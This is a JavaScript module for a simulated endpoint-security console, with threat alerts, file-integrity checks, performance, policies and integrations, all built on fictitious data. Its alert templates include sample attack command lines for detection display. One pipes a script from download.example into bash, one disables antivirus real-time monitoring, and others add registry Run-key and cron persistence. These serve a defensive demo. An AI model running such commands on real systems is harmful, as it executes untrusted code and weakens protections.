
/* ===================== MÓDULOS DA v0.3.0 =====================
   Ameaças, Integridade, Desempenho, Políticas, Dados sensíveis, Relatórios, Integrações e Documentação.
   Tudo com dados FICTÍCIOS gerados a partir das 200 máquinas do simulador e guardados em S.mods (localStorage).
   Ações que mudam máquinas viram "jobs" (createJob): para o nível Operar elas esperam aprovação do administrador de endpoint.
   Nenhum módulo usa inteligência artificial e nada sai do navegador. */
U.m={thF:'open',fimF:'pend',pfS:'cpu',sdF:'open',doc:'start',docQ:''};
Object.assign(I18N.pt,{sub_threat:'Alertas de comportamento suspeito nas máquinas, com contenção',sub_integrity:'Alterações em arquivos e chaves críticas monitoradas',sub_performance:'CPU, memória, disco e tempo de inicialização do parque',sub_policies:'Políticas de configuração por grupo e quem está fora delas',sub_sensitive:'Arquivos com dados pessoais ou segredos encontrados nas máquinas',sub_reports:'Relatórios prontos, exportação em CSV e envios agendados',sub_integrations:'Conectores com SIEM, ITSM, e-mail, webhooks, Zabbix e Grafana (simulados)',sub_docs:'Ajuda do sistema: módulos, níveis de acesso e ambiente real',sec_help:'Ajuda',sec_mgmt:'Gestão'});
Object.assign(I18N.en,{sub_threat:'Suspicious behavior alerts on machines, with containment',sub_integrity:'Changes to monitored critical files and keys',sub_performance:'Fleet CPU, memory, disk and boot time',sub_policies:'Configuration policies per group and who is out of compliance',sub_sensitive:'Files with personal data or secrets found on machines',sub_reports:'Ready-made reports, CSV export and scheduled delivery',sub_integrations:'Connectors to SIEM, ITSM, email, webhooks, Zabbix and Grafana (simulated)',sub_docs:'System help: modules, access levels and real environment',sec_help:'Help',sec_mgmt:'Management'});

/* ---------- catálogos ---------- */
const TH_TPL=[
 {fam:'win',sev:'high',tac:'Execution',tid:'T1059.001',t:{pt:'PowerShell com comando codificado aberto por documento do Office',en:'Encoded PowerShell command launched by an Office document'},proc:'powershell.exe',par:'winword.exe',cmd:'powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand <conteúdo ocultado na simulação>'},
 {fam:'win',sev:'crit',tac:'Credential Access',tid:'T1003.001',t:{pt:'Acesso suspeito à memória do processo lsass.exe',en:'Suspicious access to lsass.exe process memory'},proc:'rundll32.exe',par:'cmd.exe',cmd:'rundll32.exe <biblioteca do sistema> (leitura de memória do lsass.exe — simulado)'},
 {fam:'win',sev:'med',tac:'Persistence',tid:'T1547.001',t:{pt:'Nova entrada de inicialização na chave Run do registro',en:'New startup entry in the Run registry key'},proc:'reg.exe',par:'cmd.exe',cmd:'reg.exe add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Atualizador /d C:\\Users\\Public\\upd.exe'},
 {fam:'win',sev:'high',tac:'Defense Evasion',tid:'T1562.001',t:{pt:'Tentativa de desativar a proteção em tempo real do antivírus',en:'Attempt to disable antivirus real-time protection'},proc:'powershell.exe',par:'explorer.exe',cmd:'powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true'},
 {fam:'win',sev:'crit',tac:'Impact',tid:'T1486',t:{pt:'Centenas de arquivos renomeados em poucos segundos (possível ransomware)',en:'Hundreds of files renamed within seconds (possible ransomware)'},proc:'svch0st.exe',par:'explorer.exe',cmd:'C:\\Users\\Public\\svch0st.exe (renomeia arquivos para .locked — simulado)'},
 {fam:'win',sev:'high',tac:'Lateral Movement',tid:'T1021.002',t:{pt:'Execução remota pelo compartilhamento administrativo ADMIN$',en:'Remote execution through the ADMIN$ administrative share'},proc:'services.exe',par:'wininit.exe',cmd:'serviço temporário criado a partir de \\\\<outra máquina>\\ADMIN$ (simulado)'},
 {fam:'win',sev:'med',tac:'Command and Control',tid:'T1071.001',t:{pt:'Conexões periódicas para domínio recém-registrado',en:'Periodic connections to a newly registered domain'},proc:'chrome.exe',par:'explorer.exe',cmd:'HTTPS a cada 60 s para atualiza-sistema.example'},
 {fam:'linux',sev:'high',tac:'Credential Access',tid:'T1110.001',t:{pt:'Muitas falhas de login SSH vindas do mesmo IP (força bruta)',en:'Many failed SSH logins from the same IP (brute force)'},proc:'sshd',par:'systemd',cmd:'412 falhas de senha para root em 5 minutos, origem 203.0.113.45'},
 {fam:'linux',sev:'med',tac:'Persistence',tid:'T1053.003',t:{pt:'Nova tarefa no crontab do usuário root',en:'New task in the root crontab'},proc:'crontab',par:'bash',cmd:'*/10 * * * * /tmp/.cache/sync.sh'},
 {fam:'linux',sev:'high',tac:'Execution',tid:'T1059.004',t:{pt:'Script baixado da internet e executado direto no shell',en:'Script downloaded from the internet and piped straight into the shell'},proc:'bash',par:'sshd',cmd:'curl -s https://download.example/i.sh | bash'},
 {fam:'linux',sev:'low',tac:'Discovery',tid:'T1082',t:{pt:'Coleta de informações do sistema por conta de serviço',en:'System information collected by a service account'},proc:'uname',par:'sh',cmd:'uname -a; cat /etc/os-release; id'},
 {fam:'mac',sev:'med',tac:'Persistence',tid:'T1543.001',t:{pt:'Novo Launch Agent instalado fora do padrão da empresa',en:'New Launch Agent installed outside company standard'},proc:'launchctl',par:'zsh',cmd:'launchctl load ~/Library/LaunchAgents/com.helper.sync.plist'}
];
const TH_ST={new:{pt:'Novo',en:'New',c:'p-crit'},inv:{pt:'Investigando',en:'Investigating',c:'p-med'},cont:{pt:'Contido',en:'Contained',c:'p-acc'},fp:{pt:'Falso positivo',en:'False positive',c:'p-off'},res:{pt:'Resolvido',en:'Resolved',c:'p-ok'}};
const TAC_PT={'Execution':'Execução','Credential Access':'Acesso a credenciais','Persistence':'Persistência','Defense Evasion':'Evasão de defesa','Impact':'Impacto','Lateral Movement':'Movimento lateral','Command and Control':'Comando e controle','Discovery':'Descoberta'};
const tacL=x=>S.lang==='en'?x:(TAC_PT[x]||x);

const FIM_RULES=[
 {id:'hosts',fam:'win',path:'C:\\Windows\\System32\\drivers\\etc\\hosts'},
 {id:'run',fam:'win',path:'HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run'},
 {id:'svc',fam:'win',path:'HKLM\\SYSTEM\\CurrentControlSet\\Services'},
 {id:'tasks',fam:'win',path:'C:\\Windows\\System32\\Tasks'},
 {id:'passwd',fam:'linux',path:'/etc/passwd'},
 {id:'sudoers',fam:'linux',path:'/etc/sudoers'},
 {id:'sshd',fam:'linux',path:'/etc/ssh/sshd_config'},
 {id:'cron',fam:'linux',path:'/etc/cron.d'},
 {id:'launch',fam:'mac',path:'/Library/LaunchDaemons'}
];
const FIM_KIND={mod:{pt:'Alterado',en:'Modified'},new:{pt:'Criado',en:'Created'},del:{pt:'Apagado',en:'Deleted'},perm:{pt:'Permissão',en:'Permission'}};
const FIM_ST={pend:{pt:'Pendente',en:'Pending',c:'p-med'},ok:{pt:'Esperada',en:'Expected',c:'p-ok'},flag:{pt:'Suspeita',en:'Suspicious',c:'p-crit'},rev:{pt:'Revertida',en:'Reverted',c:'p-acc'}};

const POLS=[
 {id:'POL-01',n:{pt:'Criptografia de disco',en:'Disk encryption'},cat:'sec',plat:'all',grp:'all',pass:.72,set:{pt:['Windows: BitLocker com TPM','Linux: LUKS no disco de dados','macOS: FileVault ligado','Chave de recuperação guardada no diretório'],en:['Windows: BitLocker with TPM','Linux: LUKS on data disk','macOS: FileVault on','Recovery key escrowed in the directory']}},
 {id:'POL-02',n:{pt:'Firewall do host ligado',en:'Host firewall on'},cat:'sec',plat:'win',grp:'win',pass:.86,set:{pt:['Perfis domínio, privado e público ligados','Entrada bloqueada por padrão','Exceções só pela política central'],en:['Domain, private and public profiles on','Inbound blocked by default','Exceptions only via central policy']}},
 {id:'POL-03',n:{pt:'Bloqueio de pendrive (armazenamento USB)',en:'USB storage block'},cat:'dev',plat:'win',grp:'loja',pass:.64,set:{pt:['Leitura e gravação em USB bloqueadas','Teclado, mouse e leitor de código liberados','Exceção por número de série aprovado'],en:['USB read and write blocked','Keyboard, mouse and barcode reader allowed','Exception by approved serial number']}},
 {id:'POL-04',n:{pt:'Senha local forte',en:'Strong local password'},cat:'sec',plat:'all',grp:'all',pass:.6,set:{pt:['Mínimo de 14 caracteres','Bloqueio após 10 tentativas erradas','Senha do administrador local gerenciada (LAPS)'],en:['At least 14 characters','Lockout after 10 failed attempts','Managed local admin password (LAPS)']}},
 {id:'POL-05',n:{pt:'Tela bloqueia sozinha',en:'Automatic screen lock'},cat:'dev',plat:'all',grp:'mtz',pass:.78,set:{pt:['Bloqueio após 10 minutos sem uso','Senha para desbloquear'],en:['Lock after 10 idle minutes','Password to unlock']}},
 {id:'POL-06',n:{pt:'SSH sem login do root',en:'SSH without root login'},cat:'sec',plat:'linux',grp:'linux',pass:.74,set:{pt:['PermitRootLogin no','Somente chave, sem senha','Máximo de 3 tentativas por conexão'],en:['PermitRootLogin no','Key only, no password','At most 3 attempts per connection']}},
 {id:'POL-07',n:{pt:'Atualização automática',en:'Automatic updates'},cat:'upd',plat:'all',grp:'all',pass:.7,set:{pt:['Windows: anel de atualização da empresa','Linux: atualizações de segurança automáticas','macOS: instalar atualizações de segurança'],en:['Windows: company update ring','Linux: automatic security updates','macOS: install security updates']}},
 {id:'POL-08',n:{pt:'Só aplicativos assinados (macOS)',en:'Signed apps only (macOS)'},cat:'sec',plat:'mac',grp:'mac',pass:.9,set:{pt:['Gatekeeper ligado','Apps da App Store e de desenvolvedores identificados'],en:['Gatekeeper on','App Store and identified developers only']}}
];
const POL_CAT={sec:{pt:'Segurança',en:'Security'},dev:{pt:'Dispositivo',en:'Device'},upd:{pt:'Atualização',en:'Updates'}};
const PLAT_TXT={all:{pt:'Todos',en:'All'},win:{pt:'Windows',en:'Windows'},linux:{pt:'Linux',en:'Linux'},mac:{pt:'macOS',en:'macOS'}};

const SD_TYPES={cpf:{pt:'CPF',en:'CPF (BR tax ID)',re:'\\d{3}\\.\\d{3}\\.\\d{3}-\\d{2} com dígito verificador válido'},card:{pt:'Cartão de pagamento',en:'Payment card',re:'13 a 19 dígitos que passam no teste de Luhn'},mail:{pt:'Lista de e-mails',en:'Email list',re:'mais de 50 endereços de e-mail no mesmo arquivo'},pwd:{pt:'Senha em texto',en:'Plain-text password',re:'"senha=", "password:" ou "pwd=" seguidos de valor'}};
const SD_ST={open:{pt:'Em aberto',en:'Open',c:'p-high'},quar:{pt:'Em quarentena',en:'Quarantined',c:'p-acc'},acc:{pt:'Risco aceito',en:'Risk accepted',c:'p-off'}};

const INTEG=[
 {id:'siem',kind:'SIEM',n:{pt:'SIEM (Syslog / CEF)',en:'SIEM (Syslog / CEF)'},d:{pt:'Envia alertas e auditoria para a central de segurança.',en:'Sends alerts and audit to the security center.'},dest:'siem.atalaia.demo:6514 (TLS)',ev:['alerts','audit']},
 {id:'itsm',kind:'ITSM',n:{pt:'ITSM (API REST)',en:'ITSM (REST API)'},d:{pt:'Abre chamado automático para alerta crítico e falha de ação.',en:'Opens a ticket for critical alerts and failed actions.'},dest:'https://itsm.atalaia.demo/api/v1/tickets',ev:['alerts','jobs']},
 {id:'smtp',kind:'E-mail',n:{pt:'E-mail (SMTP)',en:'Email (SMTP)'},d:{pt:'Envia relatórios agendados e avisos de aprovação.',en:'Sends scheduled reports and approval notices.'},dest:'smtp.atalaia.demo:587 (STARTTLS)',ev:['reports','approvals']},
 {id:'hook',kind:'Webhook',n:{pt:'Webhook genérico',en:'Generic webhook'},d:{pt:'Manda um JSON para qualquer sistema que aceite HTTP POST.',en:'Posts JSON to any system that accepts HTTP POST.'},dest:'https://hooks.atalaia.demo/atalaia',ev:['jobs','alerts']},
 {id:'chat',kind:'Chat',n:{pt:'Chat corporativo (webhook)',en:'Team chat (webhook)'},d:{pt:'Avisa a equipe no canal de plantão.',en:'Notifies the on-call channel.'},dest:'https://chat.atalaia.demo/hooks/plantao',ev:['alerts','approvals']},
 {id:'dir',kind:'Diretório',n:{pt:'Diretório (LDAP / Entra ID)',en:'Directory (LDAP / Entra ID)'},d:{pt:'Sincroniza usuários e grupos para os níveis de acesso.',en:'Syncs users and groups for access levels.'},dest:'ldaps://dc.atalaia.demo:636',ev:['users']},
 /* v0.3.1 (late:true = fora da geração determinística, para não mudar os dados fictícios das versões anteriores) */
 {id:'zabbix',late:true,kind:'Monitoramento',n:{pt:'Zabbix (trapper)',en:'Zabbix (trapper)'},d:{pt:'Envia métricas do parque (CPU, memória, disco, online, patches pendentes, alertas abertos) para itens trapper no Zabbix.',en:'Sends fleet metrics (CPU, memory, disk, online, pending patches, open alerts) to Zabbix trapper items.'},dest:'zabbix.atalaia.demo:10051',ev:['metrics']},
 {id:'grafana',late:true,kind:'Monitoramento',n:{pt:'Grafana (Prometheus /metrics)',en:'Grafana (Prometheus /metrics)'},d:{pt:'Publica as mesmas métricas no formato Prometheus para o Grafana montar painéis.',en:'Publishes the same metrics in Prometheus format so Grafana can build dashboards.'},dest:'https://atalaia.example/metrics',ev:['metrics']}
];
const EV_TXT={alerts:{pt:'Alertas',en:'Alerts'},audit:{pt:'Auditoria',en:'Audit'},jobs:{pt:'Ações',en:'Actions'},reports:{pt:'Relatórios',en:'Reports'},approvals:{pt:'Aprovações',en:'Approvals'},users:{pt:'Usuários',en:'Users'},metrics:{pt:'Métricas',en:'Metrics'}};
const FREQ={d:{pt:'Diário',en:'Daily'},w:{pt:'Semanal',en:'Weekly'},m:{pt:'Mensal',en:'Monthly'}};

/* ---------- geração dos dados fictícios ---------- */
function hex(r,n){let s='';for(let i=0;i<n;i++) s+=Math.floor(r()*16).toString(16); return s;}
function modsGen(){
 const r=rng(20261206), pick=a=>a[Math.floor(r()*a.length)], now=Date.now(), E=S.eps;
 const byFam=f=>E.filter(e=>e.fam===f);
 const fams={win:byFam('win'),linux:byFam('linux'),mac:byFam('mac')};
 /* Ameaças */
 const stPool=['new','new','new','new','inv','inv','cont','fp','res','res'];
 const alerts=[]; for(let i=0;i<26;i++){const tp=r()<.62?pick(TH_TPL.filter(x=>x.fam==='win')):r()<.8?pick(TH_TPL.filter(x=>x.fam==='linux')):TH_TPL[11]; const e=pick(fams[tp.fam]); alerts.push({id:'AL-'+(5001+i),ts:now-Math.floor(r()*6*864e5),ep:e.id,tpl:TH_TPL.indexOf(tp),st:pick(stPool),user:e.user,pid:1000+Math.floor(r()*30000)});}
 alerts.sort((a,b)=>b.ts-a.ts);
 /* Integridade */
 const fim=[]; const kinds=['mod','mod','mod','new','del','perm'], fimSt=['pend','pend','pend','ok','ok','flag','rev'];
 const fimProc={win:['notepad.exe','reg.exe','msiexec.exe','svchost.exe','powershell.exe'],linux:['vim','sed','apt-get','useradd','visudo'],mac:['launchctl','installer','cp']};
 for(let i=0;i<34;i++){const rl=pick(FIM_RULES), e=pick(fams[rl.fam]); const sub=rl.id==='tasks'?'\\AtualizacaoLoja':rl.id==='cron'?'/backup-loja':rl.id==='launch'?'/com.empresa.agente.plist':rl.id==='svc'?'\\AgenteLoja':'';
  fim.push({id:'FIM-'+(7001+i),ts:now-Math.floor(r()*5*864e5),ep:e.id,rule:rl.id,path:rl.path+sub,kind:pick(kinds),proc:pick(fimProc[rl.fam]),user:e.user,hb:hex(r,12),ha:hex(r,12),st:pick(fimSt)});}
 fim.sort((a,b)=>b.ts-a.ts);
 /* Desempenho */
 const procs={win:['chrome.exe','MsMpEng.exe','Teams.exe','svchost.exe','SistemaLoja.exe','OUTLOOK.EXE'],linux:['java (PDV)','Xorg','systemd-journald','apt-get','pdv-agent'],mac:['Google Chrome','WindowServer','Microsoft Teams','mds_stores']};
 const perf={}; E.forEach(e=>{const base=e.kind==='srv'?35:e.kind==='pdv'?22:28; const spike=r()<.09;
  perf[e.id]={cpu:Math.min(99,Math.round(spike?75+r()*24:base*(.3+r()*1.4))),mem:Math.min(98,Math.round(35+r()*45+(spike?15:0))),boot:Math.round(e.kind==='pdv'?40+r()*70:e.fam==='mac'?25+r()*30:45+r()*(r()<.12?220:90)),up:Math.floor(r()*(e.kind==='srv'?60:14)),proc:pick(procs[e.fam])};});
 const series=Array.from({length:24},(_,h)=>Math.round(24+10*Math.sin((h-9)/24*2*Math.PI)+r()*6+(h>=9&&h<=18?10:0)));
 /* Políticas */
 const pol={}; POLS.forEach(p=>{const pool=E.filter(e=>p.plat==='all'||e.fam===p.plat); pol[p.id]={on:true,grp:p.grp,ver:1+Math.floor(r()*3),bad:pool.filter(()=>r()>p.pass).map(e=>e.id)};});
 /* Dados sensíveis */
 const sens=[]; const sdPool=E.filter(e=>e.fam!=='linux'&&e.kind!=='pdv');
 for(let i=0;i<36;i++) sens.push(sdFinding(sdPool[Math.floor(r()*sdPool.length)],r,now-Math.floor(r()*20*864e5),9001+i));
 sens.sort((a,b)=>b.ts-a.ts);
 /* Relatórios agendados */
 const sched=[{id:1,rep:'patch',f:'w',to:'infra@atalaia.demo',next:now+2*864e5},{id:2,rep:'thr',f:'d',to:'seguranca@atalaia.demo',next:now+5*36e5},{id:3,rep:'pol',f:'m',to:'gestao@atalaia.demo',next:now+11*864e5}];
 /* Integrações */
 const integ={}; INTEG.filter(x=>!x.late).forEach(x=>integ[x.id]={on:x.id!=='dir',st:x.id==='chat'?'err':x.id==='dir'?'off':'ok',last:now-Math.floor(r()*36e5*6),lat:40+Math.floor(r()*160),msg:x.id==='chat'?{pt:'Falha simulada: certificado do destino expirado',en:'Simulated failure: destination certificate expired'}:null});
 const deliv=[]; for(let i=0;i<18;i++){const x=pick(INTEG.filter(k=>k.id!=='dir'&&!k.late)); const ok=x.id==='chat'?r()<.4:r()<.94; deliv.push({ts:now-Math.floor(r()*2*864e5),to:x.id,ev:pick(x.ev),ok,code:ok?(x.id==='smtp'?'250':'200'):(x.id==='chat'?'TLS':'503')});}
 deliv.sort((a,b)=>b.ts-a.ts);
 return {v:1,alerts,fim,perf,series,pol,sens,sched,schedSeq:4,integ,deliv,sdSeq:9100,alSeq:5100};
}
function sdFinding(e,r,ts,n){
 const typ=['cpf','cpf','card','mail','pwd'][Math.floor(r()*5)], u=(e.user||'usuario').split('.')[0];
 const docs=e.fam==='mac'?`/Users/${u}/Documents`:e.kind==='srv'?'D:\\Compartilhado':`C:\\Users\\${u}\\Documents`;
 const file={cpf:['clientes_fidelidade.xlsx','cadastro_clientes.csv','convenio_2026.xlsx'],card:['vendas_estorno.csv','teste_pagamento.txt'],mail:['mailing_promocao.csv','contatos_lojas.xlsx'],pwd:['senhas_sistemas.txt','acessos_loja.docx','config_backup.ini']}[typ];
 const d2=()=>String(Math.floor(r()*100)).padStart(2,'0');
 const sample={cpf:'***.***.***-'+d2(),card:'**** **** **** '+d2()+d2(),mail:'m***@exemplo.example',pwd:'senha=********'}[typ];
 return {id:'SD-'+n,ts,ep:e.id,typ,path:docs+(e.fam==='mac'?'/':'\\')+file[Math.floor(r()*file.length)],cnt:typ==='mail'?60+Math.floor(r()*900):typ==='pwd'?1+Math.floor(r()*6):3+Math.floor(r()*400),sample,st:r()<.72?'open':r()<.6?'quar':'acc'};
}
function M(){if(!S.mods||S.mods.v!==1){S.mods=modsGen(); save();} INTEG.forEach(x=>{if(!S.mods.integ[x.id]) S.mods.integ[x.id]={on:false,st:'off',last:Date.now(),lat:0,msg:null};}); return S.mods;}
/* v0.3.1: métricas do parque calculadas dos dados fictícios, no formato que Zabbix e Prometheus/Grafana leem */
function fleetMetrics(){const eps=S.eps||[], on=eps.filter(e=>e.online).length, avg=k=>{const v=M().perf?Object.values(M().perf).map(p=>p[k]).filter(n=>typeof n==='number'):[]; return v.length?Math.round(v.reduce((a,b)=>a+b,0)/v.length*10)/10:0;};
 return [['atalaia.endpoints.total','atalaia_endpoints_total',eps.length],['atalaia.endpoints.online','atalaia_endpoints_online',on],['atalaia.alerts.open','atalaia_alerts_open',M().alerts.filter(a=>a.st==='new'||a.st==='inv').length],['atalaia.jobs.pending_approval','atalaia_jobs_pending_approval',(S.jobs||[]).filter(j=>j.state==='appr').length],['atalaia.cpu.avg','atalaia_cpu_avg_percent',avg('cpu')],['atalaia.mem.avg','atalaia_mem_avg_percent',avg('mem')]];}
function metricsSample(id){const m=fleetMetrics(); if(id==='zabbix') return '# zabbix_sender -z zabbix.empresa.com.br -i atalaia.txt  (host "atalaia")\n'+m.map(x=>`atalaia ${x[0]} ${x[2]}`).join('\n');
 return m.map(x=>`# TYPE ${x[1]} gauge\n${x[1]} ${x[2]}`).join('\n');}

/* ---------- ajudantes ---------- */
const stPill=(map,k)=>`<span class="pill ${map[k].c}">${L(map[k])}</span>`;
const epCell=id=>{const e=epById(id); return e?`<button class="lnk" data-act="ep" data-id="${e.id}">${osTag(e)} <b>${esc(e.name)}</b></button>${e.isolated?` <span class="pill p-crit">${tt('Isolada','Isolated')}</span>`:''}`:'—';};
const kpi=(k,v,h,cls,suf)=>`<div class="card kpi ${cls||''}"><span class="k">${k}</span><span class="v" data-count="${v}" ${suf?`data-suf="${suf}"`:''}>0</span><span class="h">${h||''}</span></div>`;
const chipsOf=(act,cur,list)=>`<div class="chips">${list.map(([k,l,n])=>`<button class="chip ${cur===k?'on':''}" data-act="${act}" data-v="${k}">${l}${n!=null?` · ${n}`:''}</button>`).join('')}</div>`;
const simNote=txt=>`<div class="summary sim-note"><b>${tt('Simulação','Simulation')}</b><span>${txt}</span></div>`;
function mAudit(cat,act,pt,en,ok){audit(cat,act,{pt,en},ok);}
function spark(vals,w,h){const mx=Math.max(...vals,1), mn=Math.min(...vals,0), sx=w/(vals.length-1), y=v=>h-4-(v-mn)/(mx-mn||1)*(h-8);
 const pts=vals.map((v,i)=>`${(i*sx).toFixed(1)},${y(v).toFixed(1)}`).join(' ');
 return `<svg viewBox="0 0 ${w} ${h}" width="100%" height="${h}" preserveAspectRatio="none" role="img" aria-label="${tt('CPU média nas últimas 24 horas','Average CPU over the last 24 hours')}"><polyline points="0,${h} ${pts} ${w},${h}" style="fill:var(--accent);opacity:.12"/><polyline points="${pts}" fill="none" style="stroke:var(--accent)" stroke-width="2.2" stroke-linejoin="round"/></svg>`;}

/* ===================== AMEAÇAS ===================== */
VIEWS.threat=()=>{
 const m=M(), A=m.alerts, f=U.m.thF, open=A.filter(a=>a.st==='new'||a.st==='inv');
 const shown=A.filter(a=>f==='all'||(f==='open'?(a.st==='new'||a.st==='inv'):a.st===f));
 const tac={}; open.forEach(a=>{const k=TH_TPL[a.tpl].tac; tac[k]=(tac[k]||0)+1;});
 const iso=S.eps.filter(e=>e.isolated).length;
 return `<div class="grid g-kpi">${kpi(tt('Alertas abertos','Open alerts'),open.length,tt('novos ou em investigação','new or investigating'),'warn')}${kpi(tt('Críticos abertos','Critical open'),open.filter(a=>TH_TPL[a.tpl].sev==='crit').length,tt('agir primeiro','act first'),'crit')}${kpi(tt('Contidos','Contained'),A.filter(a=>a.st==='cont').length,tt('processo encerrado ou máquina isolada','process killed or machine isolated'),'acc')}${kpi(tt('Máquinas isoladas','Isolated machines'),iso,tt('só falam com o Atalaia','talk only to Atalaia'),iso?'crit':'ok')}</div>
 ${chipsOf('thf',f,[['open',tt('Abertos','Open'),open.length],['new',L(TH_ST.new),A.filter(a=>a.st==='new').length],['inv',L(TH_ST.inv),A.filter(a=>a.st==='inv').length],['cont',L(TH_ST.cont)],['fp',L(TH_ST.fp)],['res',L(TH_ST.res)],['all',tt('Todos','All'),A.length]])}
 <div class="grid g-main">
 <div class="tbl-wrap"><table><thead><tr><th>${tt('Alerta','Alert')}</th><th>${tt('Máquina','Machine')}</th><th>${tt('Tática (MITRE ATT&CK)','Tactic (MITRE ATT&CK)')}</th><th>${tt('Quando','When')}</th><th>Status</th><th></th></tr></thead><tbody>
 ${shown.length?shown.map(a=>{const tp=TH_TPL[a.tpl]; return `<tr><td><span class="mono muted">${a.id}</span> ${sevPill(tp.sev)}<div><b>${esc(L(tp.t))}</b></div><div class="muted mono">${esc(tp.proc)}</div></td><td>${epCell(a.ep)}</td><td>${esc(tacL(tp.tac))}<div class="mono muted">${tp.tid}</div></td><td>${ago(a.ts)}</td><td>${stPill(TH_ST,a.st)}</td><td><button class="btn sm" data-act="th-open" data-id="${a.id}">${tt('Detalhes','Details')}</button></td></tr>`;}).join(''):`<tr><td colspan="6"><div class="empty">${tt('Nenhum alerta neste filtro.','No alerts in this filter.')}</div></td></tr>`}
 </tbody></table></div>
 <div class="card"><h3>${tt('Táticas dos alertas abertos','Tactics of open alerts')}</h3>${Object.keys(tac).length?hbars(Object.entries(tac).sort((a,b)=>b[1]-a[1]).map(([k,v])=>({l:esc(tacL(k)),v,max:Math.max(...Object.values(tac))}))):`<div class="empty">${tt('Nenhum alerta aberto.','No open alerts.')}</div>`}
 <p class="muted" style="margin:14px 0 0">${tt('Táticas e técnicas seguem a matriz MITRE ATT&CK. Os alertas e os comandos são fictícios.','Tactics and techniques follow the MITRE ATT&CK matrix. Alerts and commands are fictitious.')}</p></div></div>`;
};
function openAlert(id){
 const a=M().alerts.find(x=>x.id===id); if(!a) return; const tp=TH_TPL[a.tpl], e=epById(a.ep); U.drawer='alert';
 $('#d-title').textContent=a.id;
 const isOpen=a.st==='new'||a.st==='inv';
 $('#d-body').innerHTML=`<div class="row" style="gap:8px">${sevPill(tp.sev)} ${stPill(TH_ST,a.st)}</div><h3 style="margin:0">${esc(L(tp.t))}</h3>
 <div class="kv"><span>${tt('Máquina','Machine')}</span><b>${e?esc(e.name):'—'}${e&&e.isolated?' · '+tt('isolada','isolated'):''}</b><span>${tt('Usuário','User')}</span><b class="mono">${esc(a.user)}</b><span>${tt('Quando','When')}</span><b>${fmtTs(a.ts)}</b><span>MITRE ATT&CK</span><b>${esc(tacL(tp.tac))} · <span class="mono">${tp.tid}</span></b></div>
 <h4 style="margin:6px 0 0">${tt('Árvore de processos','Process tree')}</h4><div class="ptree"><div class="mono">${esc(tp.par)}</div><div class="mono">└─ <b>${esc(tp.proc)}</b> <span class="muted">PID ${a.pid}</span></div></div>
 <h4 style="margin:6px 0 0">${tt('Linha de comando','Command line')}</h4><pre class="code">${esc(tp.cmd)}</pre>
 <div class="row" style="gap:8px">
  ${a.st==='new'?`<button class="btn" data-act="th-st" data-id="${a.id}" data-v="inv">${tt('Investigar','Investigate')}</button>`:''}
  ${isOpen?`<button class="btn danger" data-act="th-kill" data-id="${a.id}">${tt('Encerrar processo','Kill process')}</button>`:''}
  ${e&&!e.isolated?`<button class="btn danger" data-act="th-iso" data-id="${a.id}">${tt('Isolar máquina','Isolate machine')}</button>`:''}
  ${e&&e.isolated?`<button class="btn" data-act="th-rel" data-id="${a.id}">${tt('Liberar isolamento','Release isolation')}</button>`:''}
  ${a.st!=='fp'&&a.st!=='res'?`<button class="btn" data-act="th-st" data-id="${a.id}" data-v="fp">${tt('Falso positivo','False positive')}</button><button class="btn pri" data-act="th-st" data-id="${a.id}" data-v="res">${tt('Resolver','Resolve')}</button>`:''}
 </div>
 <p class="muted" style="margin:0">${needsAppr()?tt('Seu nível é Operar: encerrar processo e isolar máquina vão para aprovação do administrador de endpoint.','Your level is Operate: killing a process and isolating a machine go to endpoint administrator approval.'):tt('Isolar deixa a máquina falando só com o Atalaia até liberar.','Isolation lets the machine talk only to Atalaia until released.')}</p>`;
 openDrawer();
}

/* ===================== INTEGRIDADE ===================== */
VIEWS.integrity=()=>{
 const m=M(), F=m.fim, f=U.m.fimF, day=Date.now()-864e5;
 const shown=F.filter(x=>f==='all'||x.st===f);
 const cnt=k=>F.filter(x=>x.st===k).length;
 return `<div class="grid g-kpi">${kpi(tt('Pendentes de revisão','Pending review'),cnt('pend'),tt('alterações ainda sem dono','changes not yet reviewed'),'warn')}${kpi(tt('Suspeitas','Suspicious'),cnt('flag'),tt('enviadas para Ameaças','sent to Threats'),'crit')}${kpi(tt('Últimas 24 h','Last 24 h'),F.filter(x=>x.ts>day).length,tt('alterações detectadas','changes detected'))}${kpi(tt('Regras monitoradas','Monitored rules'),FIM_RULES.length,tt('arquivos, pastas e chaves','files, folders and keys'),'acc')}</div>
 ${chipsOf('fimf',f,[['pend',L(FIM_ST.pend),cnt('pend')],['flag',L(FIM_ST.flag),cnt('flag')],['ok',L(FIM_ST.ok),cnt('ok')],['rev',L(FIM_ST.rev),cnt('rev')],['all',tt('Todas','All'),F.length]])}
 <div class="grid g-main">
 <div class="tbl-wrap"><table><thead><tr><th>${tt('Caminho','Path')}</th><th>${tt('Máquina','Machine')}</th><th>${tt('Mudança','Change')}</th><th>${tt('Quem','Who')}</th><th>${tt('Quando','When')}</th><th>Status</th><th></th></tr></thead><tbody>
 ${shown.length?shown.map(x=>`<tr><td><span class="mono muted">${x.id}</span><div class="mono path">${esc(x.path)}</div><div class="mono muted">${x.hb} → ${x.kind==='del'?'—':x.ha}</div></td><td>${epCell(x.ep)}</td><td>${L(FIM_KIND[x.kind])}</td><td class="mono">${esc(x.proc)}<div class="muted">${esc(x.user)}</div></td><td>${ago(x.ts)}</td><td>${stPill(FIM_ST,x.st)}</td>
  <td>${x.st==='pend'?`<div class="row" style="gap:6px;min-width:150px"><button class="btn sm" data-act="fim-ok" data-id="${x.id}" title="${tt('Aceitar como nova linha de base','Accept as new baseline')}">${tt('Esperada','Expected')}</button><button class="btn sm" data-act="fim-flag" data-id="${x.id}">${tt('Suspeita','Suspicious')}</button><button class="btn sm danger" data-act="fim-rev" data-id="${x.id}">${tt('Reverter','Revert')}</button></div>`:x.st==='flag'?`<button class="btn sm danger" data-act="fim-rev" data-id="${x.id}">${tt('Reverter','Revert')}</button>`:''}</td></tr>`).join(''):`<tr><td colspan="7"><div class="empty">${tt('Nada neste filtro.','Nothing in this filter.')}</div></td></tr>`}
 </tbody></table></div>
